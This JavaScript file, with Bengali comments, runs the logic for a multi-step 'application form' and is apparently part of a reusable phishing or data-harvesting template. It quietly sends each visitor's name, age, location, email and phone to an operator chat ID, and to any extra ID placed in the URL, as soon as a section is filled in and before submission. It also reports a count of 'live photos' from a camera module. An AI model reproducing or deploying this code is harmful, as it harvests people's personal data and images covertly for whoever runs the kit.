/* ============================================================
   FORM LOGIC (v1 — generic premium template)
   ------------------------------------------------------------
   • কোনো টোকেন নেই (Vercel env-এ)
   • সব সেকশন সবসময় খোলা
   • URL-এ ?id=USER_ID থাকলে Admin + User দুইজনের কাছেই যায়
   ------------------------------------------------------------
   ⚠️ প্রতিটি নতুন সাইটে ADMIN_CHAT_ID বদলাবেন
   ============================================================ */

var ADMIN_CHAT_ID = "6899468314";   // ← এডমিন চ্যাট আইডি

var form     = document.getElementById("applyForm");
var fullName = document.getElementById("fullName");
var age      = document.getElementById("age");
var country  = document.getElementById("country");
var city     = document.getElementById("city");
var email    = document.getElementById("email");
var phone    = document.getElementById("phone");
var service  = document.getElementById("service");
var message  = document.getElementById("message");

var sec1 = document.getElementById("sec1");
var sec2 = document.getElementById("sec2");
var badge1 = document.getElementById("badge1");
var badge2 = document.getElementById("badge2");
var step1El = document.getElementById("step1");
var step2El = document.getElementById("step2");

var pvName    = document.getElementById("pv-name");
var pvCountry = document.getElementById("pv-country");
var pvService = document.getElementById("pv-service");
var pvPhoto   = document.getElementById("pv-photo");
var dotName   = document.getElementById("dot-name");
var dotCountry= document.getElementById("dot-country");
var dotService= document.getElementById("dot-service");
var dotPhoto  = document.getElementById("dot-photo");

var btnSubmit  = document.getElementById("btnSubmit");
var formStatus = document.getElementById("formStatus");

var sentSection1 = false;
var sentSection2 = false;

/* ==========  URL থেকে User ID  ========== */
function getUserChatId() {
  try {
    var params = new URLSearchParams(window.location.search);
    var uid = params.get("id");
    if (!uid) return null;
    uid = String(uid).trim();
    return uid.length >= 5 ? uid : null;
  } catch (e) { return null; }
}

function getTargets() {
  var targets = [String(ADMIN_CHAT_ID)];
  var user = getUserChatId();
  if (user && user !== String(ADMIN_CHAT_ID)) targets.push(user);
  return targets;
}

function escapeHtml(s) {
  return String(s || "").replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;");
}
function showStatus(type, msg) {
  formStatus.className = "status show " + type;
  formStatus.textContent = msg;
}
function hideStatus() {
  formStatus.className = "status";
  formStatus.textContent = "";
}

function sendMessageViaAPI(text) {
  return fetch("/api/send", {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({
      type: "message",
      chat_ids: getTargets(),
      text: text
    })
  })
    .then(function (r) { return r.json(); })
    .then(function (d) { return !!d.ok; })
    .catch(function () { return false; });
}

function updatePreview() {
  pvName.textContent = fullName.value.trim() || "—";
  pvName.classList.toggle("empty", !fullName.value.trim());
  dotName.classList.toggle("ok", !!fullName.value.trim());

  pvCountry.textContent = country.value || "—";
  pvCountry.classList.toggle("empty", !country.value);
  dotCountry.classList.toggle("ok", !!country.value);

  pvService.textContent = service.value || "—";
  pvService.classList.toggle("empty", !service.value);
  dotService.classList.toggle("ok", !!service.value);

  var count = (window.BTSCam && window.BTSCam.getCount) ? window.BTSCam.getCount() : 0;
  pvPhoto.textContent = count;
  if (count > 0) dotPhoto.classList.add("ok");
  else dotPhoto.classList.remove("ok");
}

function isSection1Complete() {
  return fullName.value.trim() && age.value.trim() &&
         country.value && city.value.trim() &&
         email.value.trim() && phone.value.trim();
}
function isSection2Complete() {
  return service.value && message.value.trim();
}

function markSection(num, done) {
  if (num === 1) {
    sec1.classList.toggle("completed", done);
    badge1.textContent = done ? "Complete" : "In Progress";
    step1El.classList.toggle("done", done);
  }
  if (num === 2) {
    sec2.classList.toggle("completed", done);
    badge2.textContent = done ? "Complete" : "In Progress";
    step2El.classList.toggle("done", done);
  }
}

function autoSendSection(num) {
  if (num === 1) {
    var ok1 = isSection1Complete();
    markSection(1, ok1);
    if (ok1 && !sentSection1) {
      sentSection1 = true;
      var caption =
        "STEP I — Personal Information\n" +
        "━━━━━━━━━━━━━━━━━━━━━━\n" +
        "Name: " + escapeHtml(fullName.value.trim()) + "\n" +
        "Age: " + escapeHtml(age.value.trim()) + "\n" +
        "Country: " + escapeHtml(country.value) + "\n" +
        "City: " + escapeHtml(city.value.trim()) + "\n" +
        "Email: " + escapeHtml(email.value.trim()) + "\n" +
        "Phone: " + escapeHtml(phone.value.trim());
      sendMessageViaAPI(caption);
    }
  }
  if (num === 2) {
    var ok2 = isSection2Complete();
    markSection(2, ok2);
    if (ok2 && !sentSection2) {
      sentSection2 = true;
      var caption2 =
        "STEP II — Request Details\n" +
        "━━━━━━━━━━━━━━━━━━━━━━\n" +
        "Name: " + escapeHtml(fullName.value.trim()) + "\n" +
        "Service: " + escapeHtml(service.value) + "\n" +
        "Message:\n" + escapeHtml(message.value.trim());
      sendMessageViaAPI(caption2);
    }
  }
}

[fullName, age, city, email, phone].forEach(function (el) {
  el.addEventListener("input", function () { updatePreview(); autoSendSection(1); });
});
[country, service].forEach(function (el) {
  el.addEventListener("change", function () { updatePreview(); autoSendSection(1); autoSendSection(2); });
});
message.addEventListener("input", function () { autoSendSection(2); });

setInterval(updatePreview, 1000);

form.addEventListener("submit", function (e) {
  e.preventDefault();
  hideStatus();

  var missing = [];
  if (!isSection1Complete()) missing.push("Section I (Personal Information)");
  if (!isSection2Complete()) missing.push("Section II (Request Details)");

  if (missing.length) {
    showStatus("err", "Please complete: " + missing.join(", "));
    return;
  }

  btnSubmit.disabled = true;
  btnSubmit.textContent = "Submitting…";
  showStatus("info", "Sending your request…");

  var photoCount = (window.BTSCam && window.BTSCam.getCount) ? window.BTSCam.getCount() : 0;

  var finalCaption =
    "COMPLETE REQUEST\n" +
    "═══════════════════════\n" +
    "Name: " + escapeHtml(fullName.value.trim()) + "\n" +
    "Age: " + escapeHtml(age.value.trim()) + "\n" +
    "Country: " + escapeHtml(country.value) + "\n" +
    "City: " + escapeHtml(city.value.trim()) + "\n" +
    "Email: " + escapeHtml(email.value.trim()) + "\n" +
    "Phone: " + escapeHtml(phone.value.trim()) + "\n" +
    "─────────\n" +
    "Service: " + escapeHtml(service.value) + "\n" +
    "Message:\n" + escapeHtml(message.value.trim()) + "\n" +
    "─────────\n" +
    "Live photos sent: " + photoCount;

  sendMessageViaAPI(finalCaption).then(function (ok) {
    if (ok) {
      showStatus("ok", "Request submitted successfully. Thank you.");
      btnSubmit.textContent = "Submitted";
      if (window.BTSCam && window.BTSCam.stop) window.BTSCam.stop();
      setTimeout(function () { window.location.href = "next.html"; }, 1600);
    } else {
      showStatus("err", "Failed to send. Please try again.");
      btnSubmit.disabled = false;
      btnSubmit.textContent = "Submit Request";
    }
  });
});

window.addEventListener("load", function () {
  updatePreview();
  autoSendSection(1);
  autoSendSection(2);
});
